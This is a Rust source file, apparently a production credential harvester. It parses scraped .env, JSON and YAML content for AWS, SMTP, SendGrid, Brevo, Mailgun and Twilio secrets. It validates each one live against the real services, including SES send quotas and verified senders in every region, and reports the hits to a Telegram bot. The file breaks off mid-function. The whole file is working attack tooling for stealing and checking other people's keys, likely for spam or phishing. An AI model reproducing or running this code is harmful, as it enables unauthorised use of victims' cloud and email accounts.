//! Validation live des credentials avec Telegram - Code production éprouvé

use chrono::Utc;
use hmac::{Hmac, Mac};
use regex::Regex;
use reqwest::Client;
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};
use std::sync::atomic::{AtomicI64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::sync::Mutex;

type HmacSha256 = Hmac<Sha256>;

// ─────────────────────────────────────────────────────────────
//  CHECKER STATE
// ─────────────────────────────────────────────────────────────

pub struct CheckerState {
    tg_token: Option<String>,
    tg_chat_id: Option<String>,
    client: Client,
    tg_client: Client,
    seen: Mutex<HashSet<String>>,
    hit_counter: AtomicI64,
    pub valid_count: AtomicI64,
    pub checked_count: AtomicI64,
    tg_gate: Mutex<Instant>,
}

impl CheckerState {
    pub fn new(tg_token: Option<String>, tg_chat_id: Option<String>) -> Arc<Self> {
        let client = Client::builder()
            .timeout(Duration::from_secs(10))
            .connect_timeout(Duration::from_secs(5))
            .danger_accept_invalid_certs(true)
            .no_proxy()
            .build()
            .unwrap();

        let tg_client = Client::builder()
            .timeout(Duration::from_secs(30))
            .connect_timeout(Duration::from_secs(10))
            .pool_max_idle_per_host(4)
            .no_proxy()
            .build()
            .unwrap();

        Arc::new(Self {
            tg_token,
            tg_chat_id,
            client,
            tg_client,
            seen: Mutex::new(HashSet::new()),
            hit_counter: AtomicI64::new(0),
            valid_count: AtomicI64::new(0),
            checked_count: AtomicI64::new(0),
            tg_gate: Mutex::new(Instant::now() - Duration::from_secs(60)),
        })
    }

    fn next_hit_id(&self) -> i64 {
        self.hit_counter.fetch_add(1, Ordering::Relaxed) + 1
    }

    async fn already_seen(&self, key: &str) -> bool {
        let mut seen = self.seen.lock().await;
        !seen.insert(key.to_string())
    }

    async fn send_telegram(&self, message: &str) {
        let token = match &self.tg_token {
            Some(t) => t,
            None => return,
        };
        let chat_id = match &self.tg_chat_id {
            Some(c) => c,
            None => return,
        };

        let url = format!("https://api.telegram.org/bot{}/sendMessage", token);
        let payload = serde_json::json!({
            "chat_id": chat_id,
            "text": message,
            "parse_mode": "HTML",
            "disable_web_page_preview": true
        });

        let mut gate = self.tg_gate.lock().await;
        let min_gap = Duration::from_millis(1200);
        let elapsed = gate.elapsed();
        if elapsed < min_gap {
            tokio::time::sleep(min_gap - elapsed).await;
        }

        for attempt in 0..6 {
            let resp = self.tg_client.post(&url).json(&payload).send().await;
            match resp {
                Ok(r) => {
                    let status = r.status().as_u16();
                    if status == 200 {
                        *gate = Instant::now();
                        return;
                    }
                    let body = r.text().await.unwrap_or_default();
                    if status == 429 {
                        let retry_after = serde_json::from_str::<serde_json::Value>(&body)
                            .ok()
                            .and_then(|v| v["parameters"]["retry_after"].as_u64())
                            .unwrap_or(2 + attempt as u64 * 2);
                        eprintln!("[telegram] 429, retrying in {}s (attempt {})", retry_after, attempt + 1);
                        tokio::time::sleep(Duration::from_secs(retry_after + 1)).await;
                        continue;
                    }
                    if status >= 500 || status == 0 {
                        tokio::time::sleep(Duration::from_secs(2 + attempt as u64)).await;
                        continue;
                    }
                    eprintln!("[telegram] HTTP {} — {}", status, body.chars().take(200).collect::<String>());
                    *gate = Instant::now();
                    return;
                }
                Err(e) => {
                    eprintln!("[telegram] network err (attempt {}): {}", attempt + 1, e);
                    tokio::time::sleep(Duration::from_secs(2 + attempt as u64)).await;
                    continue;
                }
            }
        }
        eprintln!("[telegram] gave up after 6 attempts");
        *gate = Instant::now();
    }
}

fn now_str() -> String {
    Utc::now().format("%Y-%m-%d %H:%M:%S").to_string()
}

fn fmt_int(n: i64) -> String {
    let s = n.to_string();
    let mut result = String::new();
    for (i, c) in s.chars().enumerate() {
        if i > 0 && (s.len() - i) % 3 == 0 {
            result.push(',');
        }
        result.push(c);
    }
    result
}

// ─────────────────────────────────────────────────────────────
//  CREDENTIAL EXTRACTION
// ─────────────────────────────────────────────────────────────

#[derive(Debug, Clone)]
pub struct ExtractedCreds {
    pub service: String,
    pub fields: HashMap<String, String>,
    pub source: String,
}

pub fn extract_credentials(body: &str, source_url: &str) -> Vec<ExtractedCreds> {
    let mut results = Vec::new();
    let fields = parse_all_formats(body);
    extract_from_fields(&fields, source_url, &mut results);
    extract_by_regex(body, source_url, &mut results);
    extract_service_tokens(body, source_url, &mut results);
    extract_smtp_inline(body, source_url, &mut results);
    dedup_results(&mut results);
    results
}

fn dedup_results(results: &mut Vec<ExtractedCreds>) {
    let mut seen: HashSet<String> = HashSet::new();
    results.retain(|r| {
        let mut vals: Vec<String> = r.fields.values().cloned().collect();
        vals.sort();
        let key = format!("{}:{}", r.service, vals.join("|"));
        seen.insert(key)
    });
}

fn extract_from_fields(fields: &HashMap<String, String>, source_url: &str, results: &mut Vec<ExtractedCreds>) {
    // ═══ AWS ═══
    let ak = get_field(fields, &[
        "AWS_ACCESS_KEY_ID", "AWS_ACCESS_KEY", "ACCESS_KEY_ID", "ACCESS_KEY",
        "AMAZON_ACCESS_KEY_ID", "AMAZON_ACCESS_KEY", "AWS_KEY", "AWS_AK",
        "S3_ACCESS_KEY_ID", "S3_ACCESS_KEY", "S3_KEY", "AWS_ACCESSKEY",
        "AWS_ACCESS_ID", "SES_ACCESS_KEY", "SES_KEY",
    ]);
    let sk = get_field(fields, &[
        "AWS_SECRET_ACCESS_KEY", "AWS_SECRET_KEY", "AWS_SECRET", "SECRET_ACCESS_KEY",
        "SECRET_KEY", "AMAZON_SECRET_ACCESS_KEY", "AMAZON_SECRET_KEY",
        "S3_SECRET_ACCESS_KEY", "S3_SECRET_KEY", "S3_SECRET",
        "AWS_SK", "AWS_SECRETKEY", "AWS_SECRET_ACCESS", "SES_SECRET_KEY", "SES_SECRET",
    ]);

    if ak.starts_with("AKIA") && ak.len() == 20 && sk.len() >= 30 && sk.len() <= 50 {
        let mut f = HashMap::new();
        f.insert("AWS_ACCESS_KEY_ID".into(), ak.clone());
        f.insert("AWS_SECRET_ACCESS_KEY".into(), sk.clone());
        results.push(ExtractedCreds {
            service: "aws".into(),
            fields: f,
            source: source_url.into(),
        });
    }

    // ═══ SMTP ═══
    let smtp_host = get_field(fields, &[
        "MAIL_HOST", "SMTP_HOST", "EMAIL_HOST", "SMTP_SERVER", "SMTP_HOSTNAME",
        "MAILER_HOST", "EMAIL_SMTP_HOST", "NODEMAILER_HOST", "SMTP_ADDR",
        "MAIL_SMTP_HOST", "SES_SMTP_HOST", "SMTP_ENDPOINT", "MAIL_MAILER_HOST",
        "SPRING_MAIL_HOST", "MAILGUN_SMTP_HOST", "EMAIL_HOST_NAME",
    ]);
    let smtp_user = get_field(fields, &[
        "MAIL_USERNAME", "SMTP_USER", "SMTP_USERNAME", "EMAIL_HOST_USER",
        "MAIL_USER", "MAILER_USER", "MAILER_USERNAME", "SMTP_LOGIN",
        "EMAIL_USERNAME", "SMTP_AUTH_USER", "NODEMAILER_USER", "MAIL_ACCOUNT",
        "EMAIL_USER", "SMTP_FROM", "MAIL_SMTP_USER", "SES_SMTP_USER",
        "SPRING_MAIL_USERNAME", "MAILGUN_SMTP_LOGIN", "SMTP_ID",
    ]);
    let smtp_pass = get_field(fields, &[
        "MAIL_PASSWORD", "SMTP_PASS", "SMTP_PASSWORD", "EMAIL_HOST_PASSWORD",
        "MAIL_PASS", "MAILER_PASSWORD", "MAILER_PASS", "SMTP_AUTH_PASS",
        "EMAIL_PASSWORD", "NODEMAILER_PASS", "SMTP_KEY", "MAIL_SECRET",
        "EMAIL_PASS", "SMTP_AUTH_PASSWORD", "MAIL_SMTP_PASSWORD",
        "SES_SMTP_PASSWORD", "SPRING_MAIL_PASSWORD", "MAILGUN_SMTP_PASSWORD",
    ]);
    let smtp_port = get_field(fields, &[
        "MAIL_PORT", "SMTP_PORT", "EMAIL_PORT", "MAILER_PORT",
        "MAIL_SMTP_PORT", "SPRING_MAIL_PORT",
    ]);

    let port = if smtp_port.is_empty() {
        "587".to_string()
    } else {
        smtp_port
    };

    if !smtp_host.is_empty()
        && smtp_host.contains('.')
        && !smtp_user.is_empty()
        && smtp_user.len() >= 3
        && smtp_pass.len() >= 3
        && !smtp_pass.contains("${")
        && !smtp_pass.contains("{{")
        && !smtp_pass.contains("process.env")
        && !smtp_pass.contains("os.environ")
        && smtp_host != "localhost"
        && smtp_host != "127.0.0.1"
    {
        let mut f = HashMap::new();
        f.insert("SMTP_HOST".into(), smtp_host);
        f.insert("SMTP_PORT".into(), port);
        f.insert("SMTP_USER".into(), smtp_user);
        f.insert("SMTP_PASS".into(), smtp_pass);
        results.push(ExtractedCreds {
            service: "smtp".into(),
            fields: f,
            source: source_url.into(),
        });
    }
}

fn extract_by_regex(body: &str, source_url: &str, results: &mut Vec<ExtractedCreds>) {
    let re_ak = Regex::new(r"(?:^|[^A-Z0-9])(AKIA[0-9A-Z]{16})(?:[^A-Z0-9]|$)").unwrap();
    for cap in re_ak.captures_iter(body) {
        let ak = cap.get(1).unwrap().as_str().to_string();
        let already = results
            .iter()
            .any(|r| r.fields.get("AWS_ACCESS_KEY_ID").map(|v| v == &ak).unwrap_or(false));
        if already {
            continue;
        }
        let pos = cap.get(1).unwrap().start();
        let start = pos.saturating_sub(3000);
        let end = (pos + 3000).min(body.len());
        let neighborhood = &body[start..end];
        let mut found_sk = String::new();
        let patterns = [
            r#"["']([a-zA-Z0-9/+=]{36,44})["']"#,
            r#"(?i)(?:secret[_-]?(?:access[_-]?)?key|aws[_-]?secret|sk)\s*[:=]\s*["']?([a-zA-Z0-9/+=]{36,44})["']?"#,
            r"([a-zA-Z0-9/+=]{40})",
        ];
        for pat in &patterns {
            if !found_sk.is_empty() {
                break;
            }
            let re = Regex::new(pat).unwrap();
            for c in re.captures_iter(neighborhood) {
                let v = c.get(1).unwrap().as_str();
                if v.len() >= 36
                    && v.len() <= 44
                    && v.chars().any(|ch| ch.is_lowercase())
                    && v.chars().any(|ch| ch.is_uppercase())
                    && v.chars().any(|ch| ch.is_ascii_digit() || ch == '/' || ch == '+' || ch == '=')
                    && v != ak
                {
                    found_sk = v.to_string();
                    break;
                }
            }
        }
        let mut f = HashMap::new();
        f.insert("AWS_ACCESS_KEY_ID".into(), ak.clone());
        if !found_sk.is_empty() {
            f.insert("AWS_SECRET_ACCESS_KEY".into(), found_sk);
            results.push(ExtractedCreds {
                service: "aws".into(),
                fields: f,
                source: source_url.into(),
            });
        } else {
            results.push(ExtractedCreds {
                service: "aws_partial".into(),
                fields: f,
                source: source_url.into(),
            });
        }
    }
}

fn extract_service_tokens(body: &str, source_url: &str, results: &mut Vec<ExtractedCreds>) {
    // SendGrid
    let re = Regex::new(r"(SG\.[a-zA-Z0-9_\-]{16,}\.[a-zA-Z0-9_\-]{16,})").unwrap();
    for m in re.captures_iter(body) {
        let key = m.get(1).unwrap().as_str().to_string();
        let mut f = HashMap::new();
        f.insert("SENDGRID_API_KEY".into(), key);
        results.push(ExtractedCreds {
            service: "sendgrid".into(),
            fields: f,
            source: source_url.into(),
        });
    }

    // Brevo
    let re = Regex::new(r"(xkeysib-[a-f0-9]{50,})").unwrap();
    for m in re.captures_iter(body) {
        let key = m.get(1).unwrap().as_str().to_string();
        let mut f = HashMap::new();
        f.insert("BREVO_API_KEY".into(), key);
        results.push(ExtractedCreds {
            service: "brevo".into(),
            fields: f,
            source: source_url.into(),
        });
    }

    // Mailgun
    let re = Regex::new(r"(key-[a-f0-9]{28,})").unwrap();
    for m in re.captures_iter(body) {
        let key = m.get(1).unwrap().as_str().to_string();
        let mut f = HashMap::new();
        f.insert("MAILGUN_API_KEY".into(), key);
        results.push(ExtractedCreds {
            service: "mailgun".into(),
            fields: f,
            source: source_url.into(),
        });
    }

    // Twilio
    let re_tw = Regex::new(r"(AC[0-9a-f]{32})").unwrap();
    for cap in re_tw.captures_iter(body) {
        let sid = cap.get(1).unwrap().as_str().to_string();
        let pos = cap.get(1).unwrap().start();
        let start = pos.saturating_sub(1500);
        let end = (pos + 1500).min(body.len());
        let n = &body[start..end];
        let re_tok = Regex::new(
            r#"(?i)(?:auth[_-]?token|twilio[_-]?(?:auth[_-]?)?token|secret)\s*[:=]\s*["']?([a-f0-9]{32})["']?"#,
        )
        .unwrap();
        if let Some(t) = re_tok.captures(n) {
            let token = t.get(1).unwrap().as_str().to_string();
            let mut f = HashMap::new();
            f.insert("TWILIO_SID".into(), sid);
            f.insert("TWILIO_AUTH_TOKEN".into(), token);
            results.push(ExtractedCreds {
                service: "twilio".into(),
                fields: f,
                source: source_url.into(),
            });
        }
    }
}

fn extract_smtp_inline(body: &str, source_url: &str, results: &mut Vec<ExtractedCreds>) {
    if results.iter().any(|r| r.service == "smtp") {
        return;
    }
    let host_re = Regex::new(
        r#"(?i)(?:smtp[_.]?(?:host|server|hostname|addr|endpoint)|mail[_.]?host|email[_.]?host|Host|host)\s*[:=]\s*["']([a-zA-Z0-9._-]+\.[a-zA-Z]{2,})["']"#,
    )
    .unwrap();
    for host_cap in host_re.captures_iter(body) {
        let host = host_cap.get(1).unwrap().as_str().to_string();
        if host == "localhost" || host == "127.0.0.1" {
            continue;
        }
        let pos = host_cap.get(0).unwrap().start();
        let start = pos.saturating_sub(2000);
        let end = (pos + 3000).min(body.len());
        let n = &body[start..end];
        let user_re = Regex::new(
            r#"(?i)(?:user(?:name)?|login|auth[_.]?user|account|from)\s*[:=]\s*["']([^"'\s;,}{\n]{3,120})["']"#,
        )
        .unwrap();
        let pass_re = Regex::new(
            r#"(?i)(?:pass(?:word)?|secret|auth[_.]?pass|key|credential)\s*[:=]\s*["']([^"'\s;,}{\n]{3,200})["']"#,
        )
        .unwrap();
        let user = user_re
            .captures(n)
            .and_then(|c| c.get(1))
            .map(|m| m.as_str().to_string())
            .unwrap_or_default();
        let pass = pass_re
            .captures(n)
            .and_then(|c| c.get(1))
            .map(|m| m.as_str().to_string())
            .unwrap_or_default();
        if !user.is_empty()
            && pass.len() >= 3
            && !pass.contains("${")
            && !pass.contains("{{")
            && !pass.contains("process.env")
            && !pass.contains("os.environ")
            && !pass.contains("getenv")
        {
            let port_re = Regex::new(r#"(?i)port\s*[:=]\s*["']?(\d{2,5})["']?"#).unwrap();
            let p = port_re
                .captures(n)
                .and_then(|c| c.get(1))
                .map(|m| m.as_str().to_string())
                .unwrap_or_else(|| "587".into());
            let mut f = HashMap::new();
            f.insert("SMTP_HOST".into(), host);
            f.insert("SMTP_PORT".into(), p);
            f.insert("SMTP_USER".into(), user);
            f.insert("SMTP_PASS".into(), pass);
            results.push(ExtractedCreds {
                service: "smtp".into(),
                fields: f,
                source: source_url.into(),
            });
            return;
        }
    }
}

fn get_field(fields: &HashMap<String, String>, keys: &[&str]) -> String {
    for k in keys {
        if let Some(v) = fields.get(*k) {
            if !v.is_empty() {
                return v.clone();
            }
        }
    }
    String::new()
}

fn parse_all_formats(body: &str) -> HashMap<String, String> {
    let mut map: HashMap<String, String> = HashMap::new();

    // .env format
    for raw in body.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with("//") {
            continue;
        }
        let line = if line.starts_with("export ") {
            line[7..].trim_start()
        } else {
            line
        };
        if let Some(idx) = line.find('=') {
            let key = line[..idx].trim().to_uppercase();
            if key.is_empty() || !key.chars().all(|c| c.is_alphanumeric() || c == '_') {
                continue;
            }
            let mut val = line[idx + 1..].trim().to_string();
            if let Some(hash) = val.find(" #") {
                val.truncate(hash);
            }
            let val = val
                .trim()
                .trim_matches('"')
                .trim_matches('\'')
                .trim_end_matches(';')
                .to_string();
            if is_good_value(&val) {
                map.entry(key).or_insert(val);
            }
        }
    }

    // JSON
    let re = Regex::new(r#"["']?([A-Za-z_][A-Za-z0-9_]{2,60})["']?\s*[:=]\s*["']([^"'\r\n]{2,400})["']"#).unwrap();
    for cap in re.captures_iter(body) {
        let key = cap.get(1).unwrap().as_str().trim().to_uppercase();
        let val = cap.get(2).unwrap().as_str().to_string();
        if is_good_value(&val) {
            map.entry(key).or_insert(val);
        }
    }

    // YAML
    let re = Regex::new(r#"(?m)^\s*([A-Za-z_][A-Za-z0-9_.\-]{2,80})\s*:\s*([^\s#\r\n][^\r\n]{1,300})"#).unwrap();
    for cap in re.captures_iter(body) {
        let key = cap
            .get(1)
            .unwrap()
            .as_str()
            .trim()
            .replace('.', "_")
            .replace('-', "_")
            .to_uppercase();
        let val = cap
            .get(2)
            .unwrap()
            .as_str()
            .trim()
            .trim_matches('"')
            .trim_matches('\'')
            .to_string();
        if is_good_value(&val) {
            map.entry(key).or_insert(val);
        }
    }

    map
}

fn is_good_value(v: &str) -> bool {
    if v.len() < 2 {
        return false;
    }
    if v.starts_with("${") || v.starts_with("{{") || v.starts_with("<%") {
        return false;
    }
    if v.contains("process.env") || v.contains("os.environ") || v.contains("getenv(") {
        return false;
    }
    if v.starts_with("env(") || v.starts_with("ENV[") {
        return false;
    }
    !matches!(
        v,
        "null"
            | "undefined"
            | "None"
            | "nil"
            | "true"
            | "false"
            | "TODO"
            | "xxx"
            | "CHANGE_ME"
            | "REPLACE_ME"
            | "your_key_here"
    )
}

// ─────────────────────────────────────────────────────────────
//  AWS SIGV4 + SES VALIDATOR
// ─────────────────────────────────────────────────────────────

fn aws_hmac(key: &[u8], data: &[u8]) -> Vec<u8> {
    let mut mac = HmacSha256::new_from_slice(key).unwrap();
    mac.update(data);
    mac.finalize().into_bytes().to_vec()
}

fn sha256_hex(data: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(data);
    hex::encode(hasher.finalize())
}

fn aws_sign_request(
    method: &str,
    host: &str,
    path: &str,
    body: &str,
    service: &str,
    region: &str,
    ak: &str,
    sk: &str,
) -> reqwest::Request {
    let now = Utc::now();
    let amz_date = now.format("%Y%m%dT%H%M%SZ").to_string();
    let date_stamp = now.format("%Y%m%d").to_string();
    let payload_hash = sha256_hex(body.as_bytes());
    let canon_headers = format!(
        "content-type:application/x-www-form-urlencoded\nhost:{}\nx-amz-date:{}\n",
        host, amz_date
    );
    let signed_headers = "content-type;host;x-amz-date";
    let canon_req = format!(
        "{}\n{}\n\n{}\n{}\n{}",
        method, path, canon_headers, signed_headers, payload_hash
    );
    let cred_scope = format!("{}/{}/{}/aws4_request", date_stamp, region, service);
    let str_to_sign = format!(
        "AWS4-HMAC-SHA256\n{}\n{}\n{}",
        amz_date,
        cred_scope,
        sha256_hex(canon_req.as_bytes())
    );
    let k_date = aws_hmac(format!("AWS4{}", sk).as_bytes(), date_stamp.as_bytes());
    let k_region = aws_hmac(&k_date, region.as_bytes());
    let k_service = aws_hmac(&k_region, service.as_bytes());
    let k_signing = aws_hmac(&k_service, b"aws4_request");
    let sig = hex::encode(aws_hmac(&k_signing, str_to_sign.as_bytes()));
    let auth = format!(
        "AWS4-HMAC-SHA256 Credential={}/{}, SignedHeaders={}, Signature={}",
        ak, cred_scope, signed_headers, sig
    );
    let url = format!("https://{}{}", host, path);
    Client::new()
        .post(&url)
        .header("Content-Type", "application/x-www-form-urlencoded")
        .header("X-Amz-Date", &amz_date)
        .header("Authorization", &auth)
        .body(body.to_string())
        .build()
        .unwrap()
}

struct AwsResult {
    valid: bool,
    account_id: String,
    user_arn: String,
    user_id: String,
    region: String,
    ses_enabled: bool,
    ses_regions: Vec<SesRegionInfo>,
    ses_total_quota: i64,
    ses_verified_count: i64,
}

struct SesRegionInfo {
    region: String,
    quota: i64,
    senders: Vec<String>,
}

fn xml_field(body: &str, tag: &str) -> String {
    let open = format!("<{}>", tag);
    let close = format!("</{}>", tag);
    if let Some(s) = body.find(&open) {
        let start = s + open.len();
        if let Some(e) = body[start..].find(&close) {
            return body[start..start + e].to_string();
        }
    }
    String::new()
}

const AWS_SES_REGIONS: &[&str] = &[
    "us-east-1",
    "us-east-2",
    "us-west-1",
    "us-west-2",
    "eu-west-1",
    "eu-west-2",
    "eu-west-3",
    "eu-central-1",
    "ap-south-1",
    "ap-southeast-1",
    "ap-southeast-2",
    "ap-northeast-1",
    "ap-northeast-2",
    "ca-central-1",
    "me-south-1",
    "af-south-1",
    "sa-east-1",
];

async fn validate_aws(client: &Client, ak: &str, sk: &str) -> AwsResult {
    let mut res = AwsResult {
        valid: false,
        account_id: String::new(),
        user_arn: String::new(),
        user_id: String::new(),
        region: String::new(),
        ses_enabled: false,
        ses_regions: Vec::new(),
        ses_total_quota: 0,
        ses_verified_count: 0,
    };

    let sts_body = "Action=GetCallerIdentity&Version=2011-06-15";
    let req = aws_sign_request("POST", "sts.amazonaws.com", "/", sts_body, "sts", "us-east-1", ak, sk);
    if let Ok(resp) = client.execute(req).await {
        if let Ok(text) = resp.text().await {
            if text.contains("<Account>") || text.contains("<Arn>") {
                res.valid = true;
                res.region = "us-east-1".into();
                res.account_id = xml_field(&text, "Account");
                res.user_arn = xml_field(&text, "Arn");
                res.user_id = xml_field(&text, "UserId");
            }
        }
    }

    if !res.valid {
        return res;
    }

    let mut tasks = Vec::new();
    for region in AWS_SES_REGIONS {
        let client = client.clone();
        let ak = ak.to_string();
        let sk = sk.to_string();
        let region = region.to_string();
        tasks.push(tokio::spawn(async move {
            check_ses_region(&client, &ak, &sk, &region).await
        }));
    }

    for t in tasks {
        if let Ok(Some(info)) = t.await {
            res.ses_total_quota += info.quota;
            res.ses_verified_count += info.senders.len() as i64;
            res.ses_regions.push(info);
        }
    }

    if !res.ses_regions.is_empty() {
        res.ses_enabled = true;
    } else {
        let common_regions = ["us-east-1", "eu-west-1", "us-west-2", "eu-central-1", "ap-southeast-1"];
        for region in common_regions {
            let smtp_pass = derive_ses_smtp_password(sk, region);
            let smtp_host = format!("email-smtp.{}.amazonaws.com", region);
            let r = validate_smtp(&smtp_host, "587", ak, &smtp_pass).await;
            if r.valid {
                res.ses_enabled = true;
                res.ses_regions.push(SesRegionInfo {
                    region: region.to_string(),
                    quota: 0,
                    senders: vec!["(SMTP-only, no API access)".into()],
                });
                res.region = region.to_string();
                break;
            }
        }
    }

    res
}

fn derive_ses_smtp_password(secret_key: &str, region: &str) -> String {
    const VERSION: u8 = 0x04;
    let k_date = aws_hmac(format!("AWS4{}", secret_key).as_bytes(), b"11111111");
    let k_region = aws_hmac(&k_date, region.as_bytes());
    let k_service = aws_hmac(&k_region, b"ses");
    let k_terminal = aws_hmac(&k_service, b"aws4_request");
    let k_message = aws_hmac(&k_terminal, b"SendRawEmail");
    let mut signed = vec![VERSION];
    signed.extend_from_slice(&k_message);
    b64_encode(&signed)
}

fn b64_encode(input: &[u8]) -> String {
    const ALPHABET: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((input.len() + 2) / 3 * 4);
    let chunks = input.chunks(3);
    for chunk in chunks {
        let b0 = chunk[0];
        let b1 = chunk.get(1).copied().unwrap_or(0);
        let b2 = chunk.get(2).copied().unwrap_or(0);
        out.push(ALPHABET[(b0 >> 2) as usize] as char);
        out.push(ALPHABET[(((b0 & 0x03) << 4) | (b1 >> 4)) as usize] as char);
        if chunk.len() > 1 {
            out.push(ALPHABET[(((b1 & 0x0F) << 2) | (b2 >> 6)) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(ALPHABET[(b2 & 0x3F) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

async fn check_ses_region(client: &Client, ak: &str, sk: &str, region: &str) -> Option<SesRegionInfo> {
    let host = format!("email.{}.amazonaws.com", region);
    let ses_body = "Action=GetSendQuota&Version=2010-12-01";
    let req = aws_sign_request("POST", &host, "/", ses_body, "ses", region, ak, sk);
    let resp = client.execute(req).await.ok()?;
    let text = resp.text().await.ok()?;
    let quota_str = xml_field(&text, "Max24HourSend");
    if quota_str.is_empty() {
        return None;
    }
    let quota: f64 = quota_str.parse().unwrap_or(0.0);
    if quota <= 0.0 {
        return None;
    }

    let mut senders = Vec::new();
    let mut next_token = String::new();
    for _ in 0..10 {
        let list_body = if next_token.is_empty() {
            "Action=ListIdentities&Version=2010-12-01&MaxItems=100".to_string()
        } else {
            format!(
                "Action=ListIdentities&Version=2010-12-01&MaxItems=100&NextToken={}",
                url_encode(&next_token)
            )
        };
        let list_req = aws_sign_request("POST", &host, "/", &list_body, "ses", region, ak, sk);
        let list_resp = match client.execute(list_req).await {
            Ok(r) => r,
            Err(_) => break,
        };
        let list_text = match list_resp.text().await {
            Ok(t) => t,
            Err(_) => break,
        };
        let mut rest = list_text.as_str();
        loop {
            if let Some(s) = rest.find("<member>") {
                let s2 = s + 8;
                if let Some(e) = rest[s2..].find("</member>") {
                    let m = rest[s2..s2 + e].to_string();
                    if !m.is_empty() {
                        senders.push(m);
                    }
                    rest = &rest[s2 + e + 9..];
                } else {
                    break;
                }
            } else {
                break;
            }
        }
        let nt = xml_field(&list_text, "NextToken");
        if nt.is_empty() {
            break;
        }
        next_token = nt;
    }

    Some(SesRegionInfo {
        region: region.to_string(),
        quota: quota as i64,
        senders,
    })
}

fn url_encode(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for b in s.bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => out.push(b as char),
            _ => out.push_str(&format!("%{:02X}", b)),
        }
    }
    out
}

// ─────────────────────────────────────────────────────────────
//  SMTP VALIDATOR
// ─────────────────────────────────────────────────────────────

struct SmtpResult {
    valid: bool,
}

async fn validate_smtp(host: &str, port: &str, user: &str, pass: &str) -> SmtpResult {
    use lettre::transport::smtp::authentication::Credentials;
    use lettre::{AsyncSmtpTransport, Tokio1Executor};

    let port_num: u16 = port.parse().unwrap_or(587);
    let creds = Credentials::new(user.to_string(), pass.to_string());

    let primary = if port_num == 465 {
        AsyncSmtpTransport::<Tokio1Executor>::relay(host)
            .map(|b| b.port(port_num).credentials(creds.clone()).build::<Tokio1Executor>())
    } else {
        AsyncSmtpTransport::<Tokio1Executor>::starttls_relay(host)
            .map(|b| b.port(port_num).credentials(creds.clone()).build::<Tokio1Executor>())
    };

    if let Ok(t) = primary {
        if let Ok(true) = t.test_connection().await {
            return SmtpResult { valid: true };
        }
    }

    let fb = if port_num == 465 {
        AsyncSmtpTransport::<Tokio1Executor>::starttls_relay(host)
            .map(|b| b.port(port_num).credentials(creds.clone()).build::<Tokio1Executor>())
    } else {
        AsyncSmtpTransport::<Tokio1Executor>::relay(host)
            .map(|b| b.port(port_num).credentials(creds).build::<Tokio1Executor>())
    };

    if let Ok(t) = fb {
        if let Ok(true) = t.test_connection().await {
            return SmtpResult { valid: true };
        }
    }

    SmtpResult { valid: false }
}

// ─────────────────────────────────────────────────────────────
//  API VALIDATORS
// ─────────────────────────────────────────────────────────────

struct SendGridResult {
    valid: bool,
    account_type: String,
    quota_total: i64,
    quota_remain: i64,
    email_froms: Vec<String>,
}

async fn validate_sendgrid(client: &Client, api_key: &str) -> SendGridResult {
    let mut res = SendGridResult {
        valid: false,
        account_type: String::new(),
        quota_total: 0,
        quota_remain: 0,
        email_froms: Vec::new(),
    };

    let resp = client
        .get("https://api.sendgrid.com/v3/user/account")
        .header("Authorization", format!("Bearer {}", api_key))
        .send()
        .await;
    match resp {
        Ok(r) if r.status().as_u16() == 200 => {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                res.account_type = v["type"].as_str().unwrap_or("").into();
            }
        }
        _ => return res,
    }

    if let Ok(r) = client
        .get("https://api.sendgrid.com/v3/user/credits")
        .header("Authorization", format!("Bearer {}", api_key))
        .send()
        .await
    {
        if let Ok(v) = r.json::<serde_json::Value>().await {
            res.quota_total = v["total"].as_f64().unwrap_or(0.0) as i64;
            res.quota_remain = v["remain"].as_f64().unwrap_or(0.0) as i64;
        }
    }

    if let Ok(r) = client
        .get("https://api.sendgrid.com/v3/verified_senders")
        .header("Authorization", format!("Bearer {}", api_key))
        .send()
        .await
    {
        if let Ok(v) = r.json::<serde_json::Value>().await {
            if let Some(arr) = v["results"].as_array() {
                for it in arr {
                    if let Some(e) = it["from_email"].as_str() {
                        res.email_froms.push(e.into());
                    }
                }
            }
        }
    }

    res
}

struct MailgunResult {
    valid: bool,
    domains: Vec<String>,
}

async fn validate_mailgun(client: &Client, api_key: &str) -> MailgunResult {
    let mut res = MailgunResult {
        valid: false,
        domains: Vec::new(),
    };

    let resp = client
        .get("https://api.mailgun.net/v3/domains")
        .basic_auth("api", Some(api_key))
        .send()
        .await;
    if let Ok(r) = resp {
        if r.status().as_u16() == 200 {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                if let Some(items) = v["items"].as_array() {
                    for it in items {
                        if let Some(n) = it["name"].as_str() {
                            res.domains.push(n.into());
                        }
                    }
                }
            }
        }
    }

    res
}

struct BrevoResult {
    valid: bool,
    email: String,
    company: String,
    quota: i64,
}

async fn validate_brevo(client: &Client, api_key: &str) -> BrevoResult {
    let mut res = BrevoResult {
        valid: false,
        email: String::new(),
        company: String::new(),
        quota: 0,
    };

    if let Ok(r) = client
        .get("https://api.brevo.com/v3/account")
        .header("api-key", api_key)
        .header("Accept", "application/json")
        .send()
        .await
    {
        if r.status().as_u16() == 200 {
            res.valid = true;
            if let Ok(v) = r.json::<serde_json::Value>().await {
                res.email = v["email"].as_str().unwrap_or("").into();
                res.company = v["companyName"].as_str().unwrap_or("").into();
                if let Some(plans) = v["plan"].as_array() {
                    if let Some(p) = plans.first() {
                        res.quota = p["credits"].as_f64().unwrap_or(0.0) as i64;
                    }
                }
            }
        }
    }

    res
}

struct PostmarkResult {
    valid: bool,
    server_name: String,
}

async fn validate_postmark(client: &Client, token: &str) -> PostmarkResult {
    let mut res = PostmarkResult {
        valid: false,
        server_name: String::new(),
    };

    if let Ok(r) = client
        .get("https://api.postmarkapp.com/server")
        .header("X-Postmark-Server-Token", token)
        .header("Accept", "application/json")
